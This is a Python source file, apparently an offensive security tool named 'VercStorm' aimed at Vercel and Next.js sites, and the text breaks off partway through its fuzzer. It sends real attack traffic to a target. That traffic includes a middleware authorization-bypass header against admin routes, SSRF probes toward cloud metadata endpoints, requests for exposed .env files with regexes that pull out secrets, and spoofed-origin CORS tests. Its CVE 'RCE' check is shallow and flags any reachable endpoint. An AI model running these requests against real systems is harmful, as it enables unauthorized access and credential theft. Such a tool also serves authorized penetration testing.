#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════╗
║                    VercStorm v2.0                               ║
║        Offensive Vercel / Next.js Security Testing Suite        ║
╚══════════════════════════════════════════════════════════════════╝

Authorized Penetration Testing Tool — For Authorized Use Only
"""

import argparse
import asyncio
import concurrent.futures
import csv
import datetime
import hashlib
import html
import ipaddress
import itertools
import json
import os
import random
import re
import ssl
import subprocess
import sys
import textwrap
import time
import urllib.parse
from collections import OrderedDict
from dataclasses import dataclass, field, asdict
from pathlib import Path
from typing import Optional, List, Dict, Set, Tuple
from urllib.parse import urljoin, urlparse, parse_qs

try:
    import aiohttp
    import aiodns
    from bs4 import BeautifulSoup
    from colorama import Fore, Back, Style, init as colorama_init
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    print("[!] Required: pip install aiohttp aiodns beautifulsoup4 colorama requests")
    sys.exit(1)

colorama_init(autoreset=True)

# ═══════════════════════════════════════════════════════════════════
# CONSTANTS
# ═══════════════════════════════════════════════════════════════════

BANNER = f"""
{Fore.RED}
   __      __               _____ _             _               
   \ \    / /              / ____| |           | |              
    \ \  / /__ _ __ ___   | (___ | |_ ___  _ __| |_ _ __ ___   
     \ \/ / _ \ '__/ __|   \___ \| __/ _ \| '__| __| '_ ` _ \  
      \  /  __/ |  \__ \   ____) | || (_) | |  | |_| | | | | | 
       \/ \___|_|  |___/  |_____/ \__\___/|_|   \__|_| |_| |_| 
{Fore.YELLOW}
  ⚡ VERCSTORM — Vercel/Next.js Offensive Security Suite v2.0 ⚡
{Fore.CYAN}
  [+] CVEs: 2025-29927 | 2025-57822 | 2025-32421 | 2025-55182
  [+] 2024-51479 | 2024-56332 | 2024-47831 | 2025-46332
  [+] Modules: Recon | Scan | Fuzz | Exploit | InfoLeak | Report
{Style.RESET_ALL}
"""

# Known Vercel CVEs
CVE_DATABASE = {
    "CVE-2025-29927": {
        "name": "Next.js Middleware Authorization Bypass",
        "severity": "CRITICAL (9.1)",
        "affected": "Next.js 11.1.4-13.5.6, 14.x<14.2.25, 15.x<15.2.3",
        "method": "header_injection",
        "header": "x-middleware-subrequest",
        "value": "middleware",
        "description": "Bypass auth checks by injecting x-middleware-subrequest header"
    },
    "CVE-2025-57822": {
        "name": "Next.js SSRF via Middleware",
        "severity": "HIGH",
        "affected": "Next.js <14.2.32, <15.4.7",
        "method": "ssrf",
        "description": "SSRF via NextResponse.next() without explicit request object"
    },
    "CVE-2025-32421": {
        "name": "Next.js Cache Poisoning (Race Condition)",
        "severity": "LOW (3.7)",
        "affected": "Next.js >14.2.24, <15.1.6",
        "method": "cache_poison",
        "header": "x-now-route-matches",
        "description": "Cache poisoning via ?__nextDataRequest=1 + x-now-route-matches race condition"
    },
    "CVE-2025-55182 / CVE-2025-66478": {
        "name": "React Server Components RCE",
        "severity": "CRITICAL",
        "affected": "React 19 <19.0.1, Next.js <15.0.5 etc",
        "method": "rce_check",
        "description": "RCE via crafted requests to RSC endpoints"
    },
    "CVE-2024-51479": {
        "name": "Next.js Authorization Bypass",
        "severity": "HIGH",
        "affected": "older Next.js versions",
        "method": "auth_bypass",
        "description": "Authorization bypass in Next.js"
    },
    "CVE-2024-56332": {
        "name": "Next.js Denial of Service",
        "severity": "HIGH (7.5)",
        "affected": "older Next.js versions",
        "method": "dos",
        "description": "DoS vulnerability in Next.js"
    },
    "CVE-2024-47831": {
        "name": "Next.js Image Optimization DoS",
        "severity": "HIGH (7.5)",
        "affected": "older Next.js versions",
        "method": "image_dos",
        "description": "DoS in image optimization feature"
    },
    "CVE-2025-46332": {
        "name": "Flags SDK Information Disclosure",
        "severity": "MEDIUM (6.5)",
        "affected": "Vercel Flags SDK",
        "method": "info_disclosure",
        "description": "Information disclosure in Flags SDK for Next.js/SvelteKit"
    },
    "CVE-2025-30218": {
        "name": "Next.js Data Exposure",
        "severity": "LOW (1.7)",
        "affected": "older Next.js versions",
        "method": "data_exposure",
        "description": "Data exposure vulnerability in Next.js"
    }
}

# Vercel-specific paths to check
VERCEL_PATHS = [
    "/api/", "/api/env", "/api/deploy", "/api/config",
    "/.env", "/.env.local", "/.env.production", "/.env.development",
    "/vercel.json", "/now.json",
    "/_next/static/", "/_next/data/", "/_next/image",
    "/__nextjs_original-stack-frame",
    "/__nextjs_launch-editor",
    "/sitemap.xml", "/robots.txt",
    "/.well-known/",
    "/404", "/500", "/error",
    "/favicon.ico",
]

# Vercel bypass headers
VERCEL_BYPASS_HEADERS = [
    "x-vercel-protection-bypass",
    "x-vercel-skip-protection",
    "x-now-bypass",
    "x-middleware-subrequest",
    "x-vercel-rewrite",
    "x-vercel-id",
]

# Vercel error signatures
VERCEL_SIGNATURES = [
    "vercel", "now.sh", "zeit.co", 
    "__NEXT_DATA__", "nextjs",
    "_next/static", "x-vercel-id",
    "x-vercel-cache", "x-now-trace",
    "serverless function",
]

# Standard headers for requests
DEFAULT_HEADERS = {
    "User-Agent": "VercStorm/2.0 (Security Research Tool)",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.5",
    "Accept-Encoding": "gzip, deflate",
    "Connection": "keep-alive",
}

# ═══════════════════════════════════════════════════════════════════
# DATA CLASSES
# ═══════════════════════════════════════════════════════════════════

@dataclass
class Finding:
    """Represents a security finding."""
    title: str
    severity: str  # CRITICAL, HIGH, MEDIUM, LOW, INFO
    cve: Optional[str]
    target: str
    description: str
    evidence: str
    remediation: str
    module: str
    timestamp: str = field(default_factory=lambda: datetime.datetime.now().isoformat())

    def to_dict(self):
        return asdict(self)

@dataclass
class ScanTarget:
    """Represents a target to scan."""
    url: str
    domain: str
    subdomain: Optional[str] = None
    is_vercel: bool = False
    vercel_project: Optional[str] = None
    nextjs_version: Optional[str] = None
    headers: Dict = field(default_factory=dict)
    endpoints: List[str] = field(default_factory=list)

@dataclass
class ScanResult:
    """Overall scan results."""
    target: ScanTarget
    findings: List[Finding] = field(default_factory=list)
    start_time: str = field(default_factory=lambda: datetime.datetime.now().isoformat())
    end_time: Optional[str] = None
    
    def add_finding(self, finding: Finding):
        self.findings.append(finding)
    
    def severity_count(self, severity: str) -> int:
        return sum(1 for f in self.findings if f.severity.upper() == severity.upper())


# ═══════════════════════════════════════════════════════════════════
# NETWORKING / HTTP ENGINE
# ═══════════════════════════════════════════════════════════════════

class HTTPClient:
    """Async HTTP client with retry, proxy support, and custom headers."""
    
    def __init__(self, timeout: int = 15, proxy: Optional[str] = None,
                 threads: int = 50, delay: float = 0, verbose: bool = False):
        self.timeout = aiohttp.ClientTimeout(total=timeout)
        self.proxy = proxy
        self.threads = threads
        self.delay = delay
        self.verbose = verbose
        self.session = None
        self.semaphore = asyncio.Semaphore(threads)
    
    async def __aenter__(self):
        connector = aiohttp.TCPConnector(limit=self.threads, limit_per_host=10,
                                         ssl=False, force_close=True)
        self.session = aiohttp.ClientSession(
            connector=connector,
            timeout=self.timeout,
            headers=DEFAULT_HEADERS,
        )
        return self
    
    async def __aexit__(self, *args):
        if self.session:
            await self.session.close()
    
    async def request(self, method: str, url: str, **kwargs) -> Optional[dict]:
        """Make an HTTP request with retry logic."""
        if self.delay:
            await asyncio.sleep(random.uniform(0, self.delay))
        
        async with self.semaphore:
            for attempt in range(3):
                try:
                    start_time = time.time()
                    async with self.session.request(method, url,
                                                    proxy=self.proxy,
                                                    ssl=False,
                                                    allow_redirects=True,
                                                    **kwargs) as resp:
                        body = await resp.text()
                        elapsed = time.time() - start_time
                        return {
                            "url": str(resp.url),
                            "status": resp.status,
                            "headers": dict(resp.headers),
                            "body": body,
                            "content_type": resp.content_type,
                            "elapsed": elapsed,
                        }
                except asyncio.TimeoutError:
                    if attempt == 2:
                        return None
                    await asyncio.sleep(1)
                except Exception as e:
                    if self.verbose:
                        print(f"{Fore.YELLOW}[~] Request error {url}: {e}{Style.RESET_ALL}")
                    if attempt == 2:
                        return None
                    await asyncio.sleep(1)
        return None
    
    async def get(self, url: str, **kwargs) -> Optional[dict]:
        return await self.request("GET", url, **kwargs)
    
    async def post(self, url: str, data=None, json_data=None, **kwargs) -> Optional[dict]:
        return await self.request("POST", url, data=data, json=json_data, **kwargs)


# ═══════════════════════════════════════════════════════════════════
# MODULE 1: RECONNAISSANCE
# ═══════════════════════════════════════════════════════════════════

class ReconModule:
    """Vercel reconnaissance — CT logs, DNS, subdomain discovery."""
    
    def __init__(self, http_client, verbose: bool = False):
        self.http = http_client
        self.verbose = verbose
        self.findings = []
    
    async def is_vercel_hosted(self, url: str) -> Tuple[bool, Dict]:
        """Check if target is hosted on Vercel."""
        result = {"vercel": False, "headers": {}, "project": None, "nextjs_version": None}
        
        resp = await self.http.get(url)
        if not resp:
            return False, result
        
        h = {k.lower(): v for k, v in resp["headers"].items()}
        result["headers"] = resp["headers"]
        
        # Vercel-specific headers
        vercel_headers = ["x-vercel-id", "x-vercel-cache", "x-now-trace", 
                          "x-now-id", "x-vercel-deployment-url"]
        for vh in vercel_headers:
            if vh in h:
                result["vercel"] = True
                break
        
        # Check body for Vercel signatures
        if not result["vercel"]:
            body_lower = resp["body"].lower()[:5000]
            if any(sig in body_lower for sig in VERCEL_SIGNATURES):
                result["vercel"] = True
        
        # Extract Vercel project info from headers
        if "x-vercel-id" in h:
            # Format: region::project-name::deployment-id
            parts = h["x-vercel-id"].split("::")
            if len(parts) >= 2:
                result["project"] = parts[1]
        
        # Detect Next.js version from __NEXT_DATA__ or headers
        if "__NEXT_DATA__" in resp["body"]:
            try:
                match = re.search(r'"buildId"\s*:\s*"([^"]+)"', resp["body"])
                if match:
                    result["nextjs_version"] = f"buildId: {match.group(1)}"
            except:
                pass
        
        if "x-powered-by" in h:
            pb = h["x-powered-by"]
            if "next" in pb.lower() or "vercel" in pb.lower():
                result["vercel"] = True
        
        return result["vercel"], result
    
    async def ct_log_enum(self, domain: str, max_pages: int = 5) -> Set[str]:
        """Enumerate subdomains from Certificate Transparency logs."""
        subs = set()
        base_domain = domain.replace("*.", "").strip()
        
        # crt.sh query
        url = f"https://crt.sh/?q=%25.{base_domain}&output=json"
        if self.verbose:
            print(f"{Fore.CYAN}[*] Querying crt.sh for *.{base_domain}{Style.RESET_ALL}")
        
        resp = await self.http.get(url)
        if resp:
            try:
                data = json.loads(resp["body"])
                for entry in data:
                    name = entry.get("name_value", "")
                    for n in name.split("\n"):
                        n = n.strip().lower()
                        if n.endswith(base_domain) and n != base_domain:
                            subs.add(n)
            except:
                pass
        
        # Also query *.vercel.app if it's a vercel subdomain
        if "vercel.app" in base_domain:
            merklemap_url = f"https://www.merklemap.com/api/v1/search?query=*.{base_domain}"
            if self.verbose:
                print(f"{Fore.CYAN}[*] Querying Merklemap for *.{base_domain}{Style.RESET_ALL}")
            resp2 = await self.http.get(merklemap_url)
            if resp2:
                try:
                    data = json.loads(resp2["body"])
                    for entry in data.get("results", []):
                        name = entry.get("domain", "").strip().lower()
                        if name:
                            subs.add(name)
                except:
                    pass
        
        if self.verbose:
            print(f"{Fore.GREEN}[+] CT logs found {len(subs)} subdomains{Style.RESET_ALL}")
        
        return subs
    
    async def dns_enum(self, domain: str, wordlist: List[str]) -> Set[str]:
        """Brute-force subdomain enumeration."""
        found = set()
        resolver = aiodns.DNSResolver()
        
        async def check_sub(sub):
            fqdn = f"{sub}.{domain}"
            try:
                await resolver.query(fqdn, "A")
                found.add(fqdn)
                if self.verbose:
                    print(f"{Fore.GREEN}[+] DNS resolves: {fqdn}{Style.RESET_ALL}")
            except:
                pass
        
        tasks = [check_sub(sub) for sub in wordlist]
        await asyncio.gather(*tasks, return_exceptions=True)
        return found
    
    async def discover_endpoints(self, url: str, wordlist: List[str]) -> List[str]:
        """Discover endpoints on the target."""
        found = []
        base_url = url.rstrip("/")
        
        async def check_path(path):
            full_url = f"{base_url}{path}"
            resp = await self.http.get(full_url)
            if resp and resp["status"] not in [404, 403]:
                found.append((path, resp["status"]))
                if self.verbose:
                    status_color = Fore.GREEN if resp["status"] == 200 else Fore.YELLOW
                    print(f"{status_color}[+] {resp['status']} {full_url}{Style.RESET_ALL}")
        
        tasks = [check_path(path) for path in wordlist]
        await asyncio.gather(*tasks, return_exceptions=True)
        return found
    
    async def analyze_headers(self, url: str) -> Dict:
        """Analyze security headers."""
        resp = await self.http.get(url)
        findings = {}
        if not resp:
            return findings
        
        h = {k.lower(): v for k, v in resp["headers"].items()}
        
        # Security header checks
        checks = {
            "strict-transport-security": "HSTS",
            "content-security-policy": "CSP",
            "x-content-type-options": "X-Content-Type-Options",
            "x-frame-options": "X-Frame-Options",
            "x-xss-protection": "X-XSS-Protection",
            "referrer-policy": "Referrer-Policy",
            "permissions-policy": "Permissions-Policy",
        }
        
        for header, name in checks.items():
            if header in h:
                findings[name] = {"present": True, "value": h[header]}
            else:
                findings[name] = {"present": False, "value": None}
        
        # CORS check
        if "access-control-allow-origin" in h:
            findings["CORS"] = {"present": True, "value": h["access-control-allow-origin"]}
            if h["access-control-allow-origin"] == "*":
                findings["CORS"]["risk"] = "Wildcard CORS allowed"
        
        return findings
    
    async def run(self, domain: str, wordlist_path: Optional[str] = None) -> Dict:
        """Run full recon module."""
        print(f"{Fore.CYAN}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[RECON] Target: {domain}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}{'='*60}{Style.RESET_ALL}")
        
        results = {
            "domain": domain,
            "is_vercel": False,
            "project_info": {},
            "subdomains": set(),
            "endpoints": [],
            "headers": {},
            "cves_detected": [],
        }
        
        # Step 1: Check if hosted on Vercel
        for proto in ["https://", "http://"]:
            url = f"{proto}{domain}"
            is_vercel, info = await self.is_vercel_hosted(url)
            if is_vercel:
                results["is_vercel"] = True
                results["project_info"] = info
                print(f"{Fore.GREEN}[✓] CONFIRMED: {domain} is Vercel-hosted{Style.RESET_ALL}")
                if info.get("project"):
                    print(f"{Fore.CYAN}[*] Project: {info['project']}{Style.RESET_ALL}")
                break
        
        if not results["is_vercel"]:
            print(f"{Fore.YELLOW}[!] {domain} does not appear to be Vercel-hosted{Style.RESET_ALL}")
        
        # Step 2: CT log enumeration
        print(f"{Fore.CYAN}[*] Enumerating CT logs...{Style.RESET_ALL}")
        subs = await self.ct_log_enum(domain)
        results["subdomains"] = subs
        if subs:
            print(f"{Fore.GREEN}[+] Found {len(subs)} subdomains from CT logs{Style.RESET_ALL}")
        
        # Step 3: Check common Vercel paths
        print(f"{Fore.CYAN}[*] Probing common Vercel paths...{Style.RESET_ALL}")
        endpoints = await self.discover_endpoints(f"https://{domain}", VERCEL_PATHS)
        results["endpoints"] = endpoints
        if endpoints:
            print(f"{Fore.GREEN}[+] Discovered {len(endpoints)} endpoints{Style.RESET_ALL}")
            for path, status in endpoints:
                print(f"    {status} {path}")
        
        # Step 4: Analyze security headers
        print(f"{Fore.CYAN}[*] Analyzing security headers...{Style.RESET_ALL}")
        header_analysis = await self.analyze_headers(f"https://{domain}")
        results["headers"] = header_analysis
        
        missing = [k for k, v in header_analysis.items() if not v.get("present")]
        if missing:
            print(f"{Fore.YELLOW}[!] Missing security headers: {', '.join(missing)}{Style.RESET_ALL}")
        
        return results


# ═══════════════════════════════════════════════════════════════════
# MODULE 2: VULNERABILITY SCANNER
# ═══════════════════════════════════════════════════════════════════

class VulnScanner:
    """Vulnerability scanner for Vercel/Next.js specific CVEs."""
    
    def __init__(self, http_client, verbose: bool = False):
        self.http = http_client
        self.verbose = verbose
        self.findings = []
    
    async def test_middleware_bypass(self, url: str) -> Optional[Finding]:
        """CVE-2025-29927: Middleware Authorization Bypass via x-middleware-subrequest."""
        base = url.rstrip("/")
        
        # Try protected routes commonly behind middleware
        test_paths = [
            "/admin", "/dashboard", "/api/admin", "/api/protected",
            "/settings", "/console", "/_protected",
        ]
        
        for path in test_paths:
            test_url = f"{base}{path}"
            
            # Normal request (baseline)
            normal = await self.http.get(test_url)
            if not normal:
                continue
            
            # Request with bypass header
            bypass_headers = {
                "x-middleware-subrequest": "middleware"
            }
            bypass = await self.http.get(test_url, headers=bypass_headers)
            if not bypass:
                continue
            
            # If bypass returns different status (e.g., 200 vs 401/302), possible vulnerability
            if normal["status"] in [401, 302, 403, 307] and bypass["status"] == 200:
                return Finding(
                    title="Next.js Middleware Authorization Bypass (CVE-2025-29927)",
                    severity="CRITICAL",
                    cve="CVE-2025-29927",
                    target=test_url,
                    description=f"Authorization bypass via x-middleware-subrequest header. "
                                f"Normal: {normal['status']}, Bypass: {bypass['status']}",
                    evidence=f"Normal response status: {normal['status']}\n"
                             f"Bypass response status: {bypass['status']}\n"
                             f"Bypass body snippet: {bypass['body'][:300]}",
                    remediation="Upgrade Next.js to 12.3.5, 13.5.9, 14.2.25, or 15.2.3+. "
                                "Block x-middleware-subrequest header at reverse proxy.",
                    module="vuln_scanner"
                )
            
            # If both return 200 but content differs significantly (size mismatch > 50%)
            if normal["status"] == 200 and bypass["status"] == 200:
                n_len = len(normal["body"])
                b_len = len(bypass["body"])
                if n_len > 0 and b_len > 0:
                    ratio = min(n_len, b_len) / max(n_len, b_len)
                    if ratio < 0.4 and abs(n_len - b_len) > 1000:
                        return Finding(
                            title="Next.js Middleware Bypass Suspected (CVE-2025-29927)",
                            severity="HIGH",
                            cve="CVE-2025-29927",
                            target=test_url,
                            description=f"Response content differs significantly with bypass header. "
                                        f"Normal: {n_len} bytes, Bypass: {b_len} bytes",
                            evidence=f"Normal size: {n_len}, bypass size: {b_len}, ratio: {ratio:.2f}",
                            remediation="Investigate whether middleware was bypassed. "
                                        "Upgrade Next.js and filter x-middleware-subrequest header.",
                            module="vuln_scanner"
                        )
        
        return None
    
    async def test_ssrf_middleware(self, url: str) -> Optional[Finding]:
        """CVE-2025-57822: SSRF via NextResponse.next() in middleware."""
        base = url.rstrip("/")
        
        # Test API routes that might proxy/fetch user-controlled URLs
        test_endpoints = [
            "/api/", "/api/proxy", "/api/redirect", "/api/webhook",
            "/api/fetch", "/api/url", "/api/image", "/api/screenshot",
        ]
        
        ssrf_test_url = "http://169.254.169.254/latest/meta-data/"
        ssrf_callback_test = f"http://{random.randint(1, 255)}.{random.randint(1, 255)}.{random.randint(1, 255)}.{random.randint(1, 255)}:9999/test"
        
        for ep in test_endpoints:
            test_url = f"{base}{ep}"
            
            # Test with redirect header manipulation
            test_headers = {
                "x-forwarded-host": "evil.com",
                "location": ssrf_test_url,
                "x-vercel-forwarded-for": "127.0.0.1",
            }
            
            resp = await self.http.get(test_url, headers=test_headers)
            if resp and resp["status"] < 500:
                body_lower = resp["body"].lower()
                if any(x in body_lower for x in ["aws", "meta-data", "ami-id", "iam/"]):
                    return Finding(
                        title="SSRF via Middleware Header Forwarding (CVE-2025-57822)",
                        severity="CRITICAL",
                        cve="CVE-2025-57822",
                        target=test_url,
                        description="SSRF detected via manipulated request headers forwarded through middleware",
                        evidence=f"Response contains cloud metadata indicators\n{resp['body'][:500]}",
                        remediation="Upgrade Next.js to >=14.2.32 or >=15.4.7. "
                                    "Always pass request object explicitly: next({ request })",
                        module="vuln_scanner"
                    )
        
        return None
    
    async def test_cache_poison(self, url: str) -> Optional[Finding]:
        """CVE-2025-32421: Cache poisoning via race condition."""
        base = url.rstrip("/")
        
        # Test on a page endpoint
        test_url = f"{base}/"
        
        # Request 1: with __nextDataRequest=1
        headers_1 = {"x-now-route-matches": "1"}
        params_1 = {"__nextDataRequest": "1"}
        
        # Request 2: normal request (race for cache)
        headers_2 = {}
        
        resp1 = await self.http.get(test_url, headers=headers_1, params=params_1)
        resp2 = await self.http.get(test_url, headers=headers_2)
        
        if resp1 and resp2 and resp1["status"] == 200 and resp2["status"] == 200:
            # Check if responses are abnormally similar (cached poison)
            if resp1["body"] == resp2["body"] and "x-vercel-cache" in resp1["headers"]:
                return Finding(
                    title="Next.js Cache Poisoning Suspected (CVE-2025-32421)",
                    severity="LOW",
                    cve="CVE-2025-32421",
                    target=test_url,
                    description="Potential cache poisoning via __nextDataRequest + x-now-route-matches",
                    evidence=f"Responses identical. Cache header: {resp1['headers'].get('x-vercel-cache')}",
                    remediation="Upgrade Next.js to >=15.1.6 or >=14.2.24. "
                                "Strip x-now-route-matches header at CDN level.",
                    module="vuln_scanner"
                )
        
        return None
    
    async def test_image_ssrf(self, url: str) -> Optional[Finding]:
        """SSRF via _next/image endpoint."""
        base = url.rstrip("/")
        
        # Vercel _next/image endpoint allows testing SSRF
        test_ssrf_urls = [
            "http://169.254.169.254/latest/meta-data/",
            "http://127.0.0.1:3000/",
            "http://localhost:3000/_next/image",
        ]
        
        for ssrf_url in test_ssrf_urls:
            encoded_url = urllib.parse.quote(ssrf_url, safe='')
            image_url = f"{base}/_next/image?url={encoded_url}&w=256&q=75"
            
            resp = await self.http.get(image_url)
            if resp and resp["status"] not in [400, 403, 404]:
                if resp["status"] == 200 or "image" in (resp.get("content_type") or ""):
                    return Finding(
                        title="SSRF via _next/image Endpoint",
                        severity="HIGH",
                        cve=None,
                        target=image_url,
                        description=f"_next/image endpoint allows fetching arbitrary URLs: {ssrf_url}",
                        evidence=f"Status: {resp['status']}, Content-Type: {resp.get('content_type')}",
                        remediation="Restrict _next/image to allowed image domains only via "
                                    "next.config.js images.remotepatterns",
                        module="vuln_scanner"
                    )
        
        return None
    
    async def test_env_exposure(self, url: str) -> Optional[Finding]:
        """Test for environment variable exposure."""
        base = url.rstrip("/")
        
        # Check common env exposure endpoints
        env_paths = [
            "/.env", "/.env.local", "/.env.production", "/.env.development",
            "/api/env", "/api/config", "/api/vars",
            "/debug", "/_debug", "/_next/__env",
        ]
        
        for path in env_paths:
            test_url = f"{base}{path}"
            resp = await self.http.get(test_url)
            if resp and resp["status"] == 200:
                body = resp["body"]
                # Check for common env patterns
                env_patterns = [
                    r'(?i)(API_KEY|SECRET|PASSWORD|TOKEN|PRIVATE_KEY)[=:]\s*\S+',
                    r'(?i)(MONGODB|POSTGRES|MYSQL|REDIS|DATABASE)_URL',
                    r'(?i)(NEXT_PUBLIC|VERCEL|NOW)_[A-Z_]+',
                    r'DATABASE_URL\s*=',
                    r'JWT_SECRET\s*=',
                    r'SECRET_KEY\s*=',
                ]
                
                found_secrets = []
                for pattern in env_patterns:
                    matches = re.findall(pattern, body)
                    if matches:
                        found_secrets.extend(matches)
                
                if found_secrets:
                    return Finding(
                        title="Environment Variable / Secret Exposure",
                        severity="CRITICAL",
                        cve=None,
                        target=test_url,
                        description=f"Sensitive environment variables exposed at {path}",
                        evidence=f"Secrets found: {found_secrets[:5]}",
                        remediation="Remove .env files from deployment. Set Vercel env vars as "
                                    "'sensitive'. Use a secrets manager for production secrets.",
                        module="vuln_scanner"
                    )
        
        return None
    
    async def test_source_maps(self, url: str) -> Optional[Finding]:
        """Test for source map exposure."""
        base = url.rstrip("/")
        
        # Common source map locations
        sm_paths = [
            "/_next/static/chunks/pages/_app.js.map",
            "/_next/static/chunks/main.js.map",
            "/_next/static/webpack/*.js.map",
            "/_next/static/development/_devPagesManifest.json",
        ]
        
        for path in sm_paths:
            if "*" in path:
                continue
            test_url = f"{base}{path}"
            resp = await self.http.get(test_url)
            if resp and resp["status"] == 200 and "sourcemappingurl" in resp["body"].lower():
                return Finding(
                    title="Source Map Exposure — Full Source Code Leak",
                    severity="HIGH",
                    cve=None,
                    target=test_url,
                    description=f"Source map file accessible, revealing application source code",
                    evidence=f"Source map found at {path} ({len(resp['body'])} bytes)",
                    remediation="Disable source maps in production: set "
                                "productionBrowserSourceMaps: false in next.config.js",
                    module="vuln_scanner"
                )
        
        # Check _devPagesManifest
        manifest_url = f"{base}/_next/static/development/_devPagesManifest.json"
        resp = await self.http.get(manifest_url)
        if resp and resp["status"] == 200:
            try:
                manifest = json.loads(resp["body"])
                if "pages" in manifest:
                    return Finding(
                        title="Development Manifest — Route Enumeration via Dev Mode",
                        severity="MEDIUM",
                        cve=None,
                        target=manifest_url,
                        description="Development mode pages manifest exposed, revealing all routes",
                        evidence=f"Routes found: {list(manifest.get('pages', {}).keys())[:10]}",
                        remediation="Disable development mode in production. Set NODE_ENV=production.",
                        module="vuln_scanner"
                    )
            except:
                pass
        
        return None
    
    async def test_original_stack_frame(self, url: str) -> Optional[Finding]:
        """Test __nextjs_original-stack-frame for source leakage."""
        base = url.rstrip("/")
        
        test_url = f"{base}/__nextjs_original-stack-frame"
        resp = await self.http.get(test_url)
        
        if resp and resp["status"] == 200:
            return Finding(
                title="Next.js Original Stack Frame — Source Code Leak",
                severity="MEDIUM",
                cve=None,
                target=test_url,
                description="__nextjs_original-stack-frame endpoint reveals source code and file paths",
                evidence=f"Response ({len(resp['body'])} bytes) may contain source file paths",
                remediation="Ensure NODE_ENV=production. This endpoint is dev-only.",
                module="vuln_scanner"
            )
        
        return None
    
    async def test_cors(self, url: str) -> Optional[Finding]:
        """Test for CORS misconfiguration."""
        base = url.rstrip("/")
        
        # Test with Origin: null
        null_origin_resp = await self.http.get(base, headers={"Origin": "null"})
        if null_origin_resp:
            acao = null_origin_resp["headers"].get("access-control-allow-origin", "")
            if acao in ["*", "null"] or "null" in acao:
                return Finding(
                    title="CORS Misconfiguration — null Origin Allowed",
                    severity="HIGH",
                    cve=None,
                    target=base,
                    description=f"CORS allows null origin: {acao}",
                    evidence=f"Access-Control-Allow-Origin: {acao}",
                    remediation="Configure CORS to only allow specific trusted origins. "
                                "Avoid using null or * for sensitive endpoints.",
                    module="vuln_scanner"
                )
        
        # Test with arbitrary origin
        random_origin = f"https://evil-{random.randint(10000,99999)}.com"
        arb_origin_resp = await self.http.get(base, headers={"Origin": random_origin})
        if arb_origin_resp:
            acao = arb_origin_resp["headers"].get("access-control-allow-origin", "")
            if acao == "*" or acao == random_origin:
                return Finding(
                    title="CORS Misconfiguration — Arbitrary Origin Reflects",
                    severity="MEDIUM",
                    cve=None,
                    target=base,
                    description=f"CORS reflects arbitrary origins. Reflected: {acao}",
                    evidence=f"Access-Control-Allow-Origin: {acao}",
                    remediation="Do not reflect arbitrary origins. Use strict allowlist.",
                    module="vuln_scanner"
                )
        
        return None
    
    async def test_rsc_rce(self, url: str) -> Optional[Finding]:
        """CVE-2025-55182/CVE-2025-66478: React Server Components RCE check."""
        base = url.rstrip("/")
        
        # Test RSC endpoint
        rsc_url = f"{base}/_next/data/__rsc"
        resp = await self.http.get(rsc_url)
        
        if resp and resp["status"] not in [404, 400]:
            # Check response for RSC-related content
            body = resp["body"]
            if "react" in body.lower() or "rsc" in body.lower() or "flight" in body.lower():
                return Finding(
                    title="React Server Components Endpoint Reachable (CVE-2025-55182)",
                    severity="CRITICAL",
                    cve="CVE-2025-55182",
                    target=rsc_url,
                    description="RSC endpoint is accessible. May be vulnerable to RCE via crafted requests.",
                    evidence=f"Status: {resp['status']}, RSC endpoint responded",
                    remediation="Upgrade React to >=19.0.1 and Next.js to patched versions. "
                                "Vercel WAF should be enabled.",
                    module="vuln_scanner"
                )
        
        return None
    
    async def run_all(self, url: str) -> List[Finding]:
        """Run all vulnerability checks."""
        print(f"{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.MAGENTA}[VULN SCAN] Target: {url}{Style.RESET_ALL}")
        print(f"{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
        
        base = url.rstrip("/")
        all_findings = []
        
        tests = [
            ("Middleware Bypass (CVE-2025-29927)", self.test_middleware_bypass(base)),
            ("SSRF via Middleware (CVE-2025-57822)", self.test_ssrf_middleware(base)),
            ("Cache Poisoning (CVE-2025-32421)", self.test_cache_poison(base)),
            ("Image SSRF", self.test_image_ssrf(base)),
            ("Env Exposure", self.test_env_exposure(base)),
            ("Source Maps", self.test_source_maps(base)),
            ("Stack Frame Leak", self.test_original_stack_frame(base)),
            ("CORS", self.test_cors(base)),
            ("RSC RCE (CVE-2025-55182)", self.test_rsc_rce(base)),
        ]
        
        results = await asyncio.gather(*[t[1] for t in tests], return_exceptions=True)
        
        for (name, _), result in zip(tests, results):
            if isinstance(result, Finding):
                all_findings.append(result)
                sev = result.severity
                sev_color = Fore.RED if sev in ["CRITICAL", "HIGH"] else Fore.YELLOW
                print(f"{sev_color}[!] {sev}: {result.title}{Style.RESET_ALL}")
                print(f"    Target: {result.target}")
            elif isinstance(result, Exception) and self.verbose:
                print(f"{Fore.YELLOW}[~] {name}: {result}{Style.RESET_ALL}")
            else:
                print(f"{Fore.GREEN}[✓] {name}: Not vulnerable / Not detected{Style.RESET_ALL}")
        
        return all_findings


# ═══════════════════════════════════════════════════════════════════
# MODULE 3: FUZZER
# ═══════════════════════════════════════════════════════════════════

class FuzzerModule:
    """Directory, parameter, and header fuzzer for Vercel targets."""
    
    def __init__(self, http_client, verbose: bool = False):
        self.http = http_client
        self.verbose = verbose
        self.findings = []
    
    async def dir_fuzz(self, url: str, wordlist: List[str], extensions: List[str] = None) -> List[Finding]:
        """Directory/file fuzzing."""
        base = url.rstrip("/")
        findings = []
        
        paths_to_check = []
        for word in wordlist:
            paths_to_check.append(f"/{word}")
            if extensions:
                for ext in extensions:
                    paths_to_check.append(f"/{word}{ext}")
        
        # Limit batch size
        batch_size = min(len(paths_to_check), 200)
        paths_to_check = paths_to_check[:batch_size]
        
        async def check_path(path):
            test_url = f"{base}{path}"
            resp = await self.http.get(test_url)
            if resp and resp["status"] in [200, 201, 204, 301, 302, 303, 307, 401, 403, 500]:
                return (path, resp["status"], len(resp["body"]))
            return None
        
        print(f"{Fore.CYAN}[*] Directory fuzzing {base} ({len(paths_to_check)} paths)...{Style.RESET_ALL}")
        
        found_paths = []
        batch_results = await asyncio.gather(*[check_path(p) for p in paths_to_check], 
                                              return_exceptions=True)
        
        for result in batch_results:
            if result and isinstance(result, tuple):
